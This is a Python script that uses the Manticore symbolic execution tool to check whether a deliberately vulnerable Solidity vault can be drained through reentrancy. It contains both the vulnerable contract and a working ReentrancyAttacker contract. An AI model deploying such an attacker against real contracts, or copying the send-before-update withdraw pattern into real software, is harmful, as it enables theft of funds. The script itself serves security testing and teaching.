# Windows notes:
# - Recommended: run in WSL2 Ubuntu for easier Manticore + solc tooling.
# - If you must run native Windows: use Python 3.10+ and ensure 'manticore' installs cleanly.
#
# pip install manticore py-solc-x
# (first run will download solc 0.8.20)
from manticore.ethereum import ManticoreEVM
from solcx import compile_source, install_solc

install_solc("0.8.20")

VULN = r'''
// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;
contract VulnerableVault {
    mapping(address => uint256) public balances;
    function deposit() external payable { balances[msg.sender] += msg.value; }
    function withdraw(uint256 amount) external {
        require(balances[msg.sender] >= amount, "insufficient");
        (bool ok,) = msg.sender.call{value: amount}("");
        require(ok, "send failed");
        balances[msg.sender] -= amount;
    }
}
'''

ATK = r'''
// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;
interface IVault { function deposit() external payable; function withdraw(uint256 amount) external; }
contract ReentrancyAttacker {
    IVault public vault;
    uint256 public amount;
    uint256 public maxRounds;
    uint256 public rounds;
    constructor(address v){ vault = IVault(v); }
    function attack(uint256 _amount, uint256 _maxRounds) external payable {
        amount = _amount; maxRounds = _maxRounds; rounds=0;
        require(msg.value == _amount, "mismatch");
        vault.deposit{value:_amount}();
        vault.withdraw(_amount);
    }
    receive() external payable {
        if (rounds < maxRounds) { rounds++; vault.withdraw(amount); }
    }
}
'''

def deploy(m, src, contract_name, *args):
    out = compile_source(src, output_values=["abi", "bin"], solc_version="0.8.20")
    k = [k for k in out.keys() if k.endswith(":"+contract_name)][0]
    return m.solidity_create_contract(source_code=src, contract_name=contract_name, args=list(args))

m = ManticoreEVM()
user = m.create_account(balance=10**20)
victim = m.create_account(balance=10**20)

vault = deploy(m, VULN, "VulnerableVault")
# victim deposit fixed to seed vault liquidity
m.transaction(caller=victim, address=vault, value=10**19, data=vault.deposit())

attacker = deploy(m, ATK, "ReentrancyAttacker", vault.address)

amt = m.make_symbolic_value(name="amt")
rounds = m.make_symbolic_value(name="rounds")

m.constrain(amt > 1)
m.constrain(amt <= 10**18)     # up to 1 ETH
m.constrain(rounds >= 1)
m.constrain(rounds <= 10)      # limit reenter rounds

vault_balance_before = m.get_balance(vault.address)

m.transaction(caller=user, address=attacker, value=amt, data=attacker.attack(amt, rounds))

vault_balance_after = m.get_balance(vault.address)

# Property: vault balance decreases by more than attacker's deposit amt
for state in m.ready_states:
    if state.can_be_true(vault_balance_after < (vault_balance_before - amt)):
        state.generate_testcase("reentrancy-drain")
        print("[!] Found potential drain testcase")
        m.kill_state(state)

m.finalize()
print("Done. Check ./mcore_* output folders.")
